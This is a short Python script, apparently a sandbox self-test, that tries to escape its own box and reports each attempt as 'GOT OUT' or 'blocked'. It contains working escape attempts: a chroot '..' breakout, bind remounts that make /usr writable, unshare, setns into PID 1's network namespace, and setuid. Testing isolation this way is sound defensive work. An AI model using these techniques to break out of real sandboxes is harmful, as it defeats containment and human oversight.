# Tries to break out of the box on purpose, as a hostile program would. Prints one line for each attempt.
import ctypes,os,sys
C=ctypes.CDLL(None,use_errno=True); ok=lambda n,x: print(('  GOT OUT  ' if x else '  blocked  ')+n)
def call(f,*a): ctypes.set_errno(0); r=getattr(C,f)(*a); return r==0
MS_REMOUNT,MS_BIND=32,4096
print('  capabilities:',[l.split()[1] for l in open('/proc/self/status') if l.startswith('CapEff')][0])
def chroot_escape():
    try:
        os.chdir('/scratch'); fd=os.open('/',os.O_RDONLY); os.makedirs('/scratch/j',exist_ok=True); os.chroot('/scratch/j'); os.fchdir(fd)
        for _ in range(64): os.chdir('..')
        os.chroot('.'); return os.path.exists('/etc/passwd')  # the box has no such file, and every real disk has it
    except Exception: return False
def child(f):
    p=os.fork()
    if p==0: os._exit(0 if f() else 1)
    return os.waitpid(p,0)[1]==0
ok('see the real disk with the old chroot trick',child(chroot_escape))
ok('make /usr writable again',child(lambda: call('mount',b'none',b'/usr',None,MS_REMOUNT|MS_BIND,None)))
ok('make the input file writable again',child(lambda: call('mount',b'none',sys.argv[1].encode(),None,MS_REMOUNT|MS_BIND,None) and bool(open(sys.argv[1],'a'))))
ok('mount something new',child(lambda: call('mount',b'tmpfs',b'/scratch',b'tmpfs',0,None)))
ok('take a mount away',child(lambda: call('umount2',b'/usr',2)))
ok('find an old root folder',child(lambda: any(os.path.exists(d+'/etc/passwd') for d in ['','/.old','/old','/oldroot'])))
def ns():
    if not call('unshare',0x10000000|0x20000): return False
    return call('mount',b'none',b'/usr',None,MS_REMOUNT|MS_BIND,None)
ok('make /usr writable from a new namespace',child(ns))
ok('go back to the first network',child(lambda: call('setns',os.open('/proc/1/ns/net',os.O_RDONLY),0x40000000) and len(open('/proc/net/dev').readlines())>3))
ok('become another user',child(lambda: call('setuid',1000)))
